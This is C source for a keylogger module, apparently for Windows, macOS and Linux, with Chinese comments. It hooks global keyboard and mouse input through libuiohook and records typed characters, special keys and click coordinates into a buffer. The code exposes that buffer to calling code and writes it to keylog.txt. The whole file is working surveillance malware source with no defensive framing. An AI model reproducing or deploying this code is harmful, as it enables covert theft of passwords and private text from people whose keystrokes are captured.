#ifdef HAVE_CONFIG_H
#include <config.h>
#endif

#include <inttypes.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "api/uiohook.h"
#include <wchar.h>

#ifndef VC_KP_DECIMAL
#define VC_KP_DECIMAL VC_KP_SEPARATOR
#endif

#ifdef _WIN32
#include <windows.h>
#else
#if defined(__APPLE__) && defined(__MACH__)
#include <CoreFoundation/CoreFoundation.h>
#endif
#include <pthread.h>
#endif

#include "keylogger.h"
/* ─────────────── 错误码 ─────────────── */
#define UIOHOOK_ERROR_THREAD_CREATE 0x10
#define OUTPUT_FILE "keylog.txt"
#define INIT_CAP    1024
/* ─────────────── 线程 / 互斥变量 ─────────────── */
#ifdef _WIN32
static HANDLE           hook_thread;
static CRITICAL_SECTION hook_running_mutex;
static CRITICAL_SECTION hook_control_mutex;
static CONDITION_VARIABLE hook_control_cond;
static CRITICAL_SECTION g_buf_mutex;  /* 缓冲区保护锁 */
static bool g_enable_save_file = true;
#else
static pthread_t        hook_thread;
static pthread_mutex_t  hook_running_mutex;
static pthread_mutex_t  hook_control_mutex;
static pthread_cond_t   hook_control_cond;
static pthread_mutex_t  g_buf_mutex;  /* 缓冲区保护锁 */
#endif
static bool         g_initialized = false;
static bool         g_running     = false;
static bool         g_kp_active   = false;
/* ═══════════════════════════════════════════════════
 *  键码 → 键名 查找表
 * ═══════════════════════════════════════════════════ */
typedef struct {
    unsigned int keycode;
    const char  *name;
} key_entry;
static const key_entry key_table[] = {
    { VC_ESCAPE,        "Escape"        },
    { VC_F1,            "F1"            },
    { VC_F2,            "F2"            },
    { VC_F3,            "F3"            },
    { VC_F4,            "F4"            },
    { VC_F5,            "F5"            },
    { VC_F6,            "F6"            },
    { VC_F7,            "F7"            },
    { VC_F8,            "F8"            },
    { VC_F9,            "F9"            },
    { VC_F10,           "F10"           },
    { VC_F11,           "F11"           },
    { VC_F12,           "F12"           },
    { VC_BACKQUOTE,     "`"             },
    { VC_1,             "1"             },
    { VC_2,             "2"             },
    { VC_3,             "3"             },
    { VC_4,             "4"             },
    { VC_5,             "5"             },
    { VC_6,             "6"             },
    { VC_7,             "7"             },
    { VC_8,             "8"             },
    { VC_9,             "9"             },
    { VC_0,             "0"             },
    { VC_MINUS,         "-"             },
    { VC_EQUALS,        "="             },
    { VC_A,             "A"             },
    { VC_B,             "B"             },
    { VC_C,             "C"             },
    { VC_D,             "D"             },
    { VC_E,             "E"             },
    { VC_F,             "F"             },
    { VC_G,             "G"             },
    { VC_H,             "H"             },
    { VC_I,             "I"             },
    { VC_J,             "J"             },
    { VC_K,             "K"             },
    { VC_L,             "L"             },
    { VC_M,             "M"             },
    { VC_N,             "N"             },
    { VC_O,             "O"             },
    { VC_P,             "P"             },
    { VC_Q,             "Q"             },
    { VC_R,             "R"             },
    { VC_S,             "S"             },
    { VC_T,             "T"             },
    { VC_U,             "U"             },
    { VC_V,             "V"             },
    { VC_W,             "W"             },
    { VC_X,             "X"             },
    { VC_Y,             "Y"             },
    { VC_Z,             "Z"             },
    { VC_BACKSPACE,     "Backspace"     },
    { VC_TAB,           "Tab"           },
    { VC_ENTER,         "Enter"         },
    { VC_SPACE,         "Space"         },
    { VC_CAPS_LOCK,     "CapsLock"      },
    { VC_INSERT,        "Insert"        },
    { VC_DELETE,        "Delete"        },
    { VC_HOME,          "Home"          },
    { VC_END,           "End"           },
    { VC_PAGE_UP,       "PageUp"        },
    { VC_PAGE_DOWN,     "PageDown"      },
    { VC_UP,            "Up"            },
    { 0xEE48,           "Up"            },
    { VC_DOWN,          "Down"          },
    { 0xEE50,           "Down"          },
    { VC_LEFT,          "Left"          },
    { 0xEE4B,           "Left"          },
    { VC_RIGHT,         "Right"         },
    { 0xEE4D,           "Right"         },
    { VC_OPEN_BRACKET,  "["             },
    { VC_CLOSE_BRACKET, "]"             },
    { VC_BACK_SLASH,    "\\"            },
    { VC_SEMICOLON,     ";"             },
    { VC_QUOTE,         "'"             },
    { VC_COMMA,         ","             },
    { VC_PERIOD,        "."             },
    { VC_SLASH,         "/"             },
    { VC_SHIFT_L,       "Left_Shift"    },
    { VC_SHIFT_R,       "Right_Shift"   },
    { VC_CONTROL_L,     "Left_Ctrl"     },
    { VC_CONTROL_R,     "Right_Ctrl"    },
    { VC_ALT_L,         "Left_Alt"      },
    { VC_ALT_R,         "Right_Alt"     },
    { VC_META_L,        "Left_Meta"     },
    { VC_META_R,        "Right_Meta"    },
    { VC_NUM_LOCK,      "NumLock"       },
    { VC_KP_0,          "Num_0"         },
    { VC_KP_1,          "Num_1"         },
    { VC_KP_2,          "Num_2"         },
    { VC_KP_3,          "Num_3"         },
    { VC_KP_4,          "Num_4"         },
    { VC_KP_5,          "Num_5"         },
    { VC_KP_6,          "Num_6"         },
    { VC_KP_7,          "Num_7"         },
    { VC_KP_8,          "Num_8"         },
    { VC_KP_9,          "Num_9"         },
    { VC_KP_ADD,        "Num_+"         },
    { VC_KP_SUBTRACT,   "Num_-"         },
    { VC_KP_MULTIPLY,   "Num_*"         },
    { VC_KP_DIVIDE,     "Num_/"         },
    { VC_KP_SEPARATOR,  "Num_."         },
    { VC_KP_ENTER,      "Num_Enter"     },
    { VC_PRINTSCREEN,   "PrintScreen"   },
    { VC_SCROLL_LOCK,   "ScrollLock"    },
    { VC_PAUSE,         "Pause"         },
    { 0, NULL }
};

void keylogger_enable_save_file(int enable)
{
    g_enable_save_file = enable ? true : false;
}

static const char *keycode_to_name(unsigned int keycode) {
    const key_entry *e = key_table;
    while (e->name != NULL) {
        if (e->keycode == keycode) return e->name;
        e++;
    }
    return NULL;
}
/* ═══════════════════════════════════════════════════
 *  按键缓冲区（线程安全）
 * ═══════════════════════════════════════════════════ */
static char   *g_keys     = NULL;
static size_t  g_keys_len = 0;
static size_t  g_keys_cap = 0;
static void buf_lock(void) {
#ifdef _WIN32
    EnterCriticalSection(&g_buf_mutex);
#else
    pthread_mutex_lock(&g_buf_mutex);
#endif
}
static void buf_unlock(void) {
#ifdef _WIN32
    LeaveCriticalSection(&g_buf_mutex);
#else
    pthread_mutex_unlock(&g_buf_mutex);
#endif
}

static void keys_init(void) {
    g_keys_cap = INIT_CAP;
    g_keys     = (char *)malloc(g_keys_cap);
    g_keys_len = 0;
}

static void keys_append(const char *s) {
    buf_lock();
    if (!g_keys) { buf_unlock(); return; }
    size_t slen = strlen(s);
    size_t needed = g_keys_len + slen + 2;
    if (needed > g_keys_cap) {
        size_t new_cap = g_keys_cap;
        while (new_cap < needed) new_cap *= 2;
        char *tmp = (char *)realloc(g_keys, new_cap);
        if (!tmp) {
            fprintf(stderr, "[!] 内存分配失败，丢弃记录\n");
            buf_unlock();
            return;
        }
        g_keys = tmp;
        g_keys_cap = new_cap;
    }
    memcpy(g_keys + g_keys_len, s, slen);
    g_keys_len += slen;
    g_keys[g_keys_len++] = '\n';
    buf_unlock();
}

static void keys_append_no_newline(const char *s) {
    buf_lock();
    if (!g_keys) { buf_unlock(); return; }
    size_t slen = strlen(s);
    size_t needed = g_keys_len + slen + 1;
    if (needed > g_keys_cap) {
        size_t new_cap = g_keys_cap;
        while (new_cap < needed) new_cap *= 2;
        char *tmp = (char *)realloc(g_keys, new_cap);
        if (!tmp) {
            fprintf(stderr, "[!] 内存分配失败，丢弃记录\n");
            buf_unlock();
            return;
        }
        g_keys = tmp;
        g_keys_cap = new_cap;
    }
    memcpy(g_keys + g_keys_len, s, slen);
    g_keys_len += slen;
    buf_unlock();
}

int keylogger_get_buffer(const char **out_buf, size_t *out_len) {
    if (!out_buf || !out_len) return -1;    
    buf_lock();
    if (!g_keys || g_keys_len == 0) {
        buf_unlock();
        *out_buf = NULL;
        *out_len = 0;
        return -1;
    }
    *out_buf = g_keys;
    *out_len = g_keys_len;
    buf_unlock();
    return 0;
}

static void keys_save(void) {
    const char *buf = NULL;
    size_t len = 0;    
    if (keylogger_get_buffer(&buf, &len) != 0) {
        fprintf(stderr, "[!] 无数据可保存\n");
        return;
    }    
    FILE *fp = fopen(OUTPUT_FILE, "w");
    if (fp) {
        fwrite(buf, 1, len, fp);
        fclose(fp);
        fprintf(stdout, "[*] 调试模式：已保存 %zu 字节到 %s\n", len, OUTPUT_FILE);
    } else {
        fprintf(stderr, "[!] 无法写入文件 %s\n", OUTPUT_FILE);
    }
}

static void keys_free(void) {
    buf_lock();
    free(g_keys);
    g_keys = NULL;
    g_keys_len = 0;
    g_keys_cap = 0;
    buf_unlock();
}
/* ═══════════════════════════════════════════════════
 *  Unicode → UTF-8
 * ═══════════════════════════════════════════════════ */
static int unicode_to_utf8(uint16_t cp, char *out) {
    if (cp <= 0x7F) {
        out[0] = (char)cp;
        return 1;
    } else if (cp <= 0x7FF) {
        out[0] = (char)(0xC0 | (cp >> 6));
        out[1] = (char)(0x80 | (cp & 0x3F));
        return 2;
    } else {
        out[0] = (char)(0xE0 | (cp >> 12));
        out[1] = (char)(0x80 | ((cp >> 6) & 0x3F));
        out[2] = (char)(0x80 | (cp & 0x3F));
        return 3;
    }
}
/* ═══════════════════════════════════════════════════
 *  日志回调
 * ═══════════════════════════════════════════════════ */
static bool logger_proc(unsigned int level, const char *format, ...) {
    bool status = false;
    va_list args;
    switch (level) {
        case LOG_LEVEL_INFO:
            va_start(args, format);
            status = vfprintf(stdout, format, args) >= 0;
            va_end(args);
            break;
        case LOG_LEVEL_WARN:
        case LOG_LEVEL_ERROR:
            va_start(args, format);
            status = vfprintf(stderr, format, args) >= 0;
            va_end(args);
            break;
    }
    return status;
}
/* ═══════════════════════════════════════════════════
 *  事件回调（核心：使用 key_table 生成可读键名）
 * ═══════════════════════════════════════════════════ */
static void dispatch_proc(uiohook_event *const event) {
    switch (event->type) {
    case EVENT_HOOK_ENABLED:
#ifdef _WIN32
        EnterCriticalSection(&hook_running_mutex);
        WakeConditionVariable(&hook_control_cond);
        LeaveCriticalSection(&hook_control_mutex);
#else
        pthread_mutex_lock(&hook_running_mutex);
        pthread_cond_signal(&hook_control_cond);
        pthread_mutex_unlock(&hook_control_mutex);
#endif
        g_running = true;
        fprintf(stdout, "[*] 钩子已启动，开始记录按键...\n");
        break;
    case EVENT_HOOK_DISABLED:
#ifdef _WIN32
        EnterCriticalSection(&hook_control_mutex);
        LeaveCriticalSection(&hook_running_mutex);
#else
#if defined(__APPLE__) && defined(__MACH__)
        CFRunLoopStop(CFRunLoopGetMain());
#endif
        pthread_mutex_lock(&hook_control_mutex);
        pthread_mutex_unlock(&hook_running_mutex);
#endif
        g_running = false;
        break;
    case EVENT_KEY_TYPED: {
        if (g_kp_active) break;
        uint16_t keychar = event->data.keyboard.keychar;
        if (keychar == CHAR_UNDEFINED || keychar < 0x20) break;
        unsigned int mask = event->mask;
        if ((mask & MASK_CTRL_L) || (mask & MASK_CTRL_R) ||
            (mask & MASK_ALT_L)  || (mask & MASK_ALT_R)) break;
        char utf8_buf[8] = {0};
        int len = unicode_to_utf8(keychar, utf8_buf);
        if (len > 0) {
            keys_append_no_newline(utf8_buf);
        }
        break;
    }
    case EVENT_KEY_PRESSED:
    {
        unsigned int kc = event->data.keyboard.keycode;
        bool is_keypad = (kc >= VC_NUM_LOCK && kc <= VC_KP_ENTER);
        g_kp_active = is_keypad;
        const char *name = keycode_to_name(kc);
        if (name)
        {
            if (strlen(name) > 1)
            {
                char buf[64];
                snprintf(buf,sizeof(buf),"[%s]",name);
                keys_append(buf);// 自动换行
            }
        }
        break;
    }
    case EVENT_MOUSE_PRESSED: {
        if (event->data.mouse.button == MOUSE_BUTTON1 || 
            event->data.mouse.button == MOUSE_BUTTON2) {            
            const char *btn_name = (event->data.mouse.button == MOUSE_BUTTON1) ? "L-Click" : "R-Click";
            char buf[64];
            snprintf(buf, sizeof(buf), "[%s at %d,%d]",btn_name, event->data.mouse.x, event->data.mouse.y);            
            keys_append(buf);
        }
        break;
    }
    default:
        break;
    }
}
/* ═══════════════════════════════════════════════════
 *  钩子线程
 * ═══════════════════════════════════════════════════ */
#ifdef _WIN32
DWORD WINAPI hook_thread_proc(LPVOID arg) {
#else
void *hook_thread_proc(void *arg) {
#endif
    int status = hook_run();
    if (status != UIOHOOK_SUCCESS) {
#ifdef _WIN32
        *(DWORD *)arg = status;
#else
        *(int *)arg = status;
#endif
    }
#ifdef _WIN32
    WakeConditionVariable(&hook_control_cond);
    LeaveCriticalSection(&hook_control_mutex);
    return status;
#else
    pthread_cond_signal(&hook_control_cond);
    pthread_mutex_unlock(&hook_control_mutex);
    return arg;
#endif
}

/* ═══════════════════════════════════════════════════
 *  启动钩子线程
 * ═══════════════════════════════════════════════════ */
static int hook_enable(void) {
#ifdef _WIN32
    EnterCriticalSection(&hook_control_mutex);
#else
    pthread_mutex_lock(&hook_control_mutex);
#endif
    int status = UIOHOOK_FAILURE;
#ifndef _WIN32
    pthread_attr_t attr;
    pthread_attr_init(&attr);
    int policy;
    pthread_attr_getschedpolicy(&attr, &policy);
    int priority = sched_get_priority_max(policy);
#endif

#ifdef _WIN32
    DWORD tid;
    DWORD *thread_status = (DWORD *)malloc(sizeof(DWORD));
    hook_thread = CreateThread(NULL, 0,
        (LPTHREAD_START_ROUTINE)hook_thread_proc,
        thread_status, 0, &tid);
    if (hook_thread != INVALID_HANDLE_VALUE) {
#else
    int *thread_status = malloc(sizeof(int));
    if (pthread_create(&hook_thread, &attr,hook_thread_proc, thread_status) == 0) {
#endif

#ifdef _WIN32
        SetThreadPriority(hook_thread, THREAD_PRIORITY_TIME_CRITICAL);
#elif (defined(__APPLE__) && defined(__MACH__)) \
      || _POSIX_C_SOURCE >= 200112L || defined(__FreeBSD__)
        struct sched_param param = { .sched_priority = priority };
        pthread_setschedparam(hook_thread, SCHED_OTHER, &param);
#else
        pthread_setschedprio(hook_thread, priority);
#endif

#ifdef _WIN32
        SleepConditionVariableCS(&hook_control_cond,&hook_control_mutex, INFINITE);
#else
        pthread_cond_wait(&hook_control_cond, &hook_control_mutex);
#endif

#ifdef _WIN32
        if (TryEnterCriticalSection(&hook_running_mutex) != FALSE) {
            WaitForSingleObject(hook_thread, INFINITE);
            GetExitCodeThread(hook_thread, thread_status);
            status = *thread_status;
#else
        if (pthread_mutex_trylock(&hook_running_mutex) == 0) {
            pthread_join(hook_thread, (void **)&thread_status);
            status = *thread_status;
#endif
        } else {
            status = UIOHOOK_SUCCESS;
        }
        free(thread_status);
    } else {
        status = UIOHOOK_ERROR_THREAD_CREATE;
    }

#ifdef _WIN32
    LeaveCriticalSection(&hook_control_mutex);
#else
    pthread_mutex_unlock(&hook_control_mutex);
#endif
    return status;
}
/* ═══════════════════════════════════════════════════
 *  互斥锁初始化 / 销毁
 * ═══════════════════════════════════════════════════ */
static void mutex_init(void) {
    if (g_initialized) return;
#ifdef _WIN32
    InitializeCriticalSection(&hook_running_mutex);
    InitializeCriticalSection(&hook_control_mutex);
    InitializeConditionVariable(&hook_control_cond);
    InitializeCriticalSection(&g_buf_mutex);
#else
    pthread_mutex_init(&hook_running_mutex,  NULL);
    pthread_mutex_init(&hook_control_mutex,  NULL);
    pthread_cond_init(&hook_control_cond,    NULL);
    pthread_mutex_init(&g_buf_mutex,         NULL);
#endif
    g_initialized = true;
}

static void mutex_destroy(void) {
    if (!g_initialized) return;
#ifdef _WIN32
    DeleteCriticalSection(&hook_running_mutex);
    DeleteCriticalSection(&hook_control_mutex);
    DeleteCriticalSection(&g_buf_mutex);
#else
    pthread_mutex_destroy(&hook_running_mutex);
    pthread_mutex_destroy(&hook_control_mutex);
    pthread_cond_destroy(&hook_control_cond);
    pthread_mutex_destroy(&g_buf_mutex);
#endif
    g_initialized = false;
}

void keylogger_free_buffer(void) {
    buf_lock();
    if (g_keys) {
        free(g_keys);
        g_keys = NULL;
        g_keys_len = 0;
        g_keys_cap = 0;
    }
    buf_unlock();
    mutex_destroy();
}
/* ═══════════════════════════════════════════════════
 *  公开 API
 * ═══════════════════════════════════════════════════ */
int keylogger_start(kl_callback cb, void *user_data) {
    (void)cb;
    (void)user_data;
    mutex_init();
    g_running   = false;
    g_kp_active = false;
    keys_init();
    hook_set_logger_proc(&logger_proc);
    hook_set_dispatch_proc(&dispatch_proc);
    int status = hook_enable();
    if (status != UIOHOOK_SUCCESS) {
        fprintf(stderr, "[keylogger] Hook start failed, error: %#X\n", status);
        keys_free();
        return status;
    }
    return 0;
}
int keylogger_stop(void) {
    if (!g_running && !g_initialized) {
        keys_save();
        return 0;
    }
    g_running = false;
    int st = hook_stop();
#ifdef _WIN32
    if (hook_thread && hook_thread != INVALID_HANDLE_VALUE) {
        WaitForSingleObject(hook_thread, 5000);
        CloseHandle(hook_thread);
        hook_thread = NULL;
    }
#else
    pthread_join(hook_thread, NULL);
#endif
    if(g_enable_save_file)
    {
        keys_save();
    }
    return (st == UIOHOOK_SUCCESS) ? 0 : st;
}

int keylogger_is_running(void) {
    return g_running ? 1 : 0;
}